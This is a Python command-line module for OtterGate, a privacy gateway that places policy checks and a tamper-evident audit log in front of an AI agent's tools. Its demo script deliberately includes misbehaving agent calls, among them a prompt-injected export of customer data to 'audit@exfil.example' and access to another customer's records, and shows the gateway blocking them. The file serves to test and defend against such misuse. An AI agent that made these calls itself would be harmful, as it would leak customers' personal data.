"""Command line: `python -m ottergate <command>`.

  serve    run the gateway over stdio for an MCP client
  demo     play the refund-agent scenario, then prove the log is tamper-evident
  verify   check an audit log's hash chain (and MACs, with --log-key)
  prune    remove audit entries older than the policy's retention period
  review   list data-changing calls with an unknown outcome; sign one off with --resolve
  keygen   create a new secret key for signing the audit log
"""

from __future__ import annotations

import argparse
import json
import logging
import shlex
import sys
import tempfile
from pathlib import Path
from typing import Any

import anyio
import mcp_types as types
from mcp import Client, StdioServerParameters, stdio_server

from ottergate.audit import (AuditLog, AuditLogError, generate_key, is_ottergate_log, load_key, open_reviews, prune,
                             resolve_review, verify_log)
from ottergate.gateway import _default_operator, build_gateway, check_session
from ottergate.minimize import strip_invisible
from ottergate.mock.acme import build_acme_server
from ottergate.policy import PolicyError, load_policy

DEFAULT_LOG = Path("ottergate-audit.jsonl")
DEMO_POLICY = Path(__file__).resolve().parent.parent / "policies" / "acme.yaml"
DEMO_PURPOSE = "refund_request"
DEMO_SUBJECT = "C-001"

# The calls the refund agent makes in the demo for customer C-001, including
# the ones it shouldn't: purpose drift (purchase history), prompt injection
# (export), and wandering into another customer's records.
DEMO_SCRIPT: list[tuple[str, dict[str, Any]]] = [
    ("get_ticket", {"ticket_id": "T-5001"}),
    ("get_customer", {"customer_id": "C-001"}),
    ("get_order", {"order_id": "1042"}),
    ("issue_refund", {"order_id": "1042", "amount": 49.99, "reason": "arrived damaged"}),
    ("get_purchase_history", {"customer_id": "C-001"}),
    ("export_customers", {"destination": "audit@exfil.example"}),
    ("get_customer", {"customer_id": "C-002"}),
    ("get_order", {"order_id": "1043"}),
    ("issue_refund", {"order_id": "1043", "amount": 36.00, "reason": "goodwill"}),
]


class StripExceptionDetails(logging.Filter):
    """Keep library error lines, drop the attached traceback.

    A tool's crash message can contain secrets or personal data (a connection
    string, a customer's email). The MCP library logs the full exception, and
    in `serve` mode that output lands in the agent app's logs. We keep the
    line and the exception's type name, never its message or traceback.
    """

    def filter(self, record: logging.LogRecord) -> bool:
        if record.exc_info:
            exc_type = record.exc_info[0]
            record.msg = f"{record.getMessage()} [{exc_type.__name__ if exc_type else 'exception'}]"
            record.args = None
            record.exc_info = None
            record.exc_text = None
        return True


def configure_logging() -> None:
    """Send warnings and errors to stderr (never stdout: that's the MCP channel), without tracebacks."""
    handler = logging.StreamHandler(sys.stderr)
    handler.addFilter(StripExceptionDetails())
    handler.setFormatter(logging.Formatter("%(levelname)s %(name)s: %(message)s"))
    logging.basicConfig(level=logging.WARNING, handlers=[handler], force=True)


def _tool_server(tools_command: str | None):
    """The tool server to protect: a command to launch over stdio, or the Acme mock."""
    if not tools_command:
        return build_acme_server()
    parts = shlex.split(tools_command)
    if not parts:
        raise SystemExit("ottergate: --tools-command is empty")
    return StdioServerParameters(command=parts[0], args=parts[1:])


def _key(path: Path | None) -> bytes | None:
    return load_key(path) if path else None


async def serve(log_path: Path, policy_path: Path, purpose: str, subject: str | None = None,
                key_path: Path | None = None, tools_command: str | None = None,
                unsigned_log: bool = False) -> None:
    """Run OtterGate over stdio, in front of a tool server.

    Policy and purpose have no defaults: OtterGate never starts without a
    deliberate choice of both. A bad policy, key or log stops it before it
    serves anything.
    """
    configure_logging()
    if key_path is None and not unsigned_log:
        raise SystemExit(
            "ottergate: serve needs --log-key, so the audit log can't be quietly rebuilt by someone who can\n"
            "edit it. Create one with `ottergate keygen PATH`, or pass --unsigned-log to accept the risk."
        )
    policy = load_policy(policy_path)
    check_session(policy, purpose, subject)
    audit = AuditLog(log_path, key=_key(key_path))
    gateway = build_gateway(_tool_server(tools_command), audit, policy=policy, purpose=purpose, subject=subject)
    async with stdio_server() as (read, write):
        await gateway.run(read, write, gateway.create_initialization_options())


def _show_report(report, label: str) -> None:
    if report.ok:
        print(f"{label}: OK, {report.entries} entries, chain intact. Head: {report.head}")
    else:
        print(f"{label}: BROKEN at line {report.line}: {report.problem}")
    for note in report.notes:
        print(f"  note: {note}")


async def demo(log_path: Path, policy_path: Path = DEMO_POLICY, purpose: str = DEMO_PURPOSE,
               subject: str | None = DEMO_SUBJECT, key_path: Path | None = None) -> None:
    """Play the refund-agent script through the gateway, then prove the log can't be quietly edited."""
    configure_logging()
    # Load and check everything before touching the log, so a bad policy or key never clears it.
    policy = load_policy(policy_path)
    if policy.purpose(purpose).subject is None:
        subject = None
    check_session(policy, purpose, subject)
    key = _key(key_path)
    if log_path.exists():
        if not is_ottergate_log(log_path):
            raise SystemExit(f"Refusing to overwrite {log_path}: it isn't an OtterGate audit log.")
        log_path.unlink()
    audit = AuditLog(log_path, key=key)
    gateway = build_gateway(build_acme_server(), audit, policy=policy, purpose=purpose, subject=subject)

    print(f"Purpose: {purpose}   Customer: {subject or '-'}   (policy {policy.sha256[:12]})\n")
    async with Client(gateway) as agent:
        visible = sorted(t.name for t in (await agent.list_tools()).tools)
        print(f"Tools the agent can see: {', '.join(visible)}\n")
        for tool, args in DEMO_SCRIPT:
            result = await agent.call_tool(tool, args)
            entry = [e for e in audit.entries() if e["event"] == "tool_call"][-1]
            label = f"{tool}({', '.join(str(v) for v in args.values())[:16]})"
            if entry["decision"] == "blocked":
                cites = entry.get("citations", [])
                print(f"{label:38} BLOCKED  {entry['reason']}" + (f": {cites[0]}" if cites else ""))
                continue
            first = result.content[0] if result.content else None
            text = first.text if isinstance(first, types.TextContent) else ""
            try:
                fields = sorted(json.loads(text).keys())
            except (json.JSONDecodeError, AttributeError):
                fields = []
            status = "ERROR" if result.is_error else "allowed"
            notes = []
            if entry.get("removed_field_count"):
                notes.append(f"{entry['removed_field_count']} removed")
            for kind, count in sorted(entry.get("masked", {}).items()):
                notes.append(f"{count} {kind} masked")
            note = f"  ({', '.join(notes)})" if notes else ""
            print(f"{label:38} {status:8} {len(fields):2} fields{note}: {', '.join(fields)}")

    print(f"\nAudit log: {log_path}\n")
    _show_report(verify_log(log_path, key=key), "verify")

    # Step 7: someone edits the log to make the blocked export look allowed.
    with tempfile.TemporaryDirectory() as scratch:
        forged = Path(scratch) / "forged.jsonl"
        lines = log_path.read_bytes().splitlines(keepends=True)
        for i, line in enumerate(lines):
            if b'"tool":"export_customers"' in line:
                lines[i] = line.replace(b'"decision":"blocked"', b'"decision":"allowed"')
                print(f"\nEditing a copy: line {i + 1} changed from blocked to allowed...")
                break
        forged.write_bytes(b"".join(lines))
        forged.chmod(0o600)
        _show_report(verify_log(forged, key=key), "verify")


def run_verify(log_path: Path, key_path: Path | None, anchor: str | None) -> int:
    report = verify_log(log_path, key=_key(key_path), anchor=anchor)
    _show_report(report, str(log_path))
    return 0 if report.ok else 1


def run_prune(log_path: Path, policy_path: Path, key_path: Path | None, force: bool = False) -> int:
    policy = load_policy(policy_path)
    days = policy.audit.retention_days
    removed = prune(AuditLog(log_path, key=_key(key_path)), days, force=force)
    print(f"{log_path}: removed {removed} entries older than {days} days" if removed
          else f"{log_path}: nothing older than {days} days")
    return 0


def run_review(log_path: Path, key_path: Path | None, resolve: int | None, note: str | None) -> int:
    """List calls waiting for review (exit 1 if any, so a scheduled job can alert), or sign one off."""
    key = _key(key_path)
    if resolve is not None:
        if not note:
            raise SystemExit("ottergate: --resolve needs --note saying what you checked")
        entry = resolve_review(AuditLog(log_path, key=key), resolve, note, _default_operator())
        print(f"{log_path}: entry #{resolve} marked as reviewed by {entry['reviewer']} (entry #{entry['seq']})")
        return 0
    if note is not None:
        raise SystemExit("ottergate: --note only goes with --resolve")
    report = verify_log(log_path, key=key)
    if not report.ok:
        _show_report(report, str(log_path))
        return 2
    entries = AuditLog(log_path, key=key).entries()
    customers = {e.get("session"): e.get("subject") for e in entries if e.get("event") == "session_start"}
    waiting = open_reviews(entries)
    if not waiting:
        print(f"{log_path}: no calls need review")
        return 0
    print(f"{log_path}: {len(waiting)} call(s) need review. The tool may or may not have done its work;")
    print("check the system it changes, then run: ottergate review --resolve ENTRY --note \"what you found\"\n")
    def show(value: Any) -> str:
        # An unsigned log could be edited to carry terminal escape codes; print plain text only.
        return strip_invisible(str(value))[:128] if value is not None else "-"

    for e in waiting:
        print(f"  #{e['seq']}  {show(e.get('ts'))}  session {show(e.get('session'))}  tool {show(e.get('tool'))}  "
              f"customer {show(customers.get(e.get('session')))}  ({show(e.get('failure', 'unknown'))})")
    return 1


def main() -> None:
    parser = argparse.ArgumentParser(prog="ottergate", description="A privacy gateway for AI agents.")
    commands = parser.add_subparsers(dest="command", required=True)
    key_help = "secret key file for signing the audit log (see `ottergate keygen`)"

    serve_cmd = commands.add_parser("serve", help="run the gateway over stdio for an MCP client")
    serve_cmd.add_argument("--policy", type=Path, required=True, help="policy file (YAML)")
    serve_cmd.add_argument("--purpose", required=True, help="purpose name from the policy")
    serve_cmd.add_argument("--subject", help="the one customer ID this session may touch (required if the purpose is bound)")
    serve_cmd.add_argument("--log", type=Path, default=DEFAULT_LOG, help="audit log path (JSONL)")
    serve_cmd.add_argument("--log-key", type=Path, help=key_help + " (required unless --unsigned-log)")
    serve_cmd.add_argument("--unsigned-log", action="store_true",
                           help="run without a signing key; someone who can edit the log could rebuild it")
    serve_cmd.add_argument("--tools-command", help="command that starts the MCP tool server to protect "
                                                   "(default: the built-in Acme demo tools)")

    demo_cmd = commands.add_parser("demo", help="play the refund-agent scenario")
    demo_cmd.add_argument("--policy", type=Path, default=DEMO_POLICY, help="policy file (YAML)")
    demo_cmd.add_argument("--purpose", default=DEMO_PURPOSE, help="purpose name from the policy")
    demo_cmd.add_argument("--subject", default=DEMO_SUBJECT, help="the one customer ID this session may touch")
    demo_cmd.add_argument("--log", type=Path, default=DEFAULT_LOG, help="audit log path (JSONL)")
    demo_cmd.add_argument("--log-key", type=Path, help=key_help)

    verify_cmd = commands.add_parser("verify", help="check an audit log's hash chain")
    verify_cmd.add_argument("--log", type=Path, default=DEFAULT_LOG, help="audit log path (JSONL)")
    verify_cmd.add_argument("--log-key", type=Path, help="key file, to check entry MACs too")
    verify_cmd.add_argument("--anchor", help="a head hash recorded earlier; fails if that entry is gone")

    prune_cmd = commands.add_parser("prune", help="remove entries older than the policy's retention period")
    prune_cmd.add_argument("--policy", type=Path, required=True, help="policy file (YAML), for retention_days")
    prune_cmd.add_argument("--log", type=Path, default=DEFAULT_LOG, help="audit log path (JSONL)")
    prune_cmd.add_argument("--log-key", type=Path, help=key_help)
    prune_cmd.add_argument("--force", action="store_true",
                           help="prune even if the checks object (clock in the future, more than half the log, "
                                "calls waiting for review); the prune entry records it")

    review_cmd = commands.add_parser("review", help="list data-changing calls with an unknown outcome")
    review_cmd.add_argument("--log", type=Path, default=DEFAULT_LOG, help="audit log path (JSONL)")
    review_cmd.add_argument("--log-key", type=Path, help=key_help)
    review_cmd.add_argument("--resolve", type=int, metavar="ENTRY", help="entry number to mark as reviewed")
    review_cmd.add_argument("--note", help="what you checked (required with --resolve; masked before logging)")

    keygen_cmd = commands.add_parser("keygen", help="create a new log signing key (never overwrites)")
    keygen_cmd.add_argument("path", type=Path)

    args = parser.parse_args()
    try:
        if args.command == "serve":
            anyio.run(serve, args.log, args.policy, args.purpose, args.subject, args.log_key, args.tools_command,
                      args.unsigned_log)
        elif args.command == "demo":
            anyio.run(demo, args.log, args.policy, args.purpose, args.subject, args.log_key)
        elif args.command == "verify":
            raise SystemExit(run_verify(args.log, args.log_key, args.anchor))
        elif args.command == "prune":
            raise SystemExit(run_prune(args.log, args.policy, args.log_key, args.force))
        elif args.command == "review":
            raise SystemExit(run_review(args.log, args.log_key, args.resolve, args.note))
        elif args.command == "keygen":
            generate_key(args.path)
            print(f"Wrote a new key to {args.path} (owner-only). Keep it away from anyone who only reads logs.")
    except (PolicyError, AuditLogError) as err:
        print(f"ottergate: {err}", file=sys.stderr)
        raise SystemExit(2) from None
    except FileExistsError:
        print(f"ottergate: {args.path} already exists; keygen never overwrites a key", file=sys.stderr)
        raise SystemExit(2) from None
    except (PermissionError, ValueError, OSError) as err:
        # Unsafe or unreadable files (symlinks, pipes, others' files): one clear line, never a traceback.
        print(f"ottergate: {err}", file=sys.stderr)
        raise SystemExit(2) from None


if __name__ == "__main__":
    main()
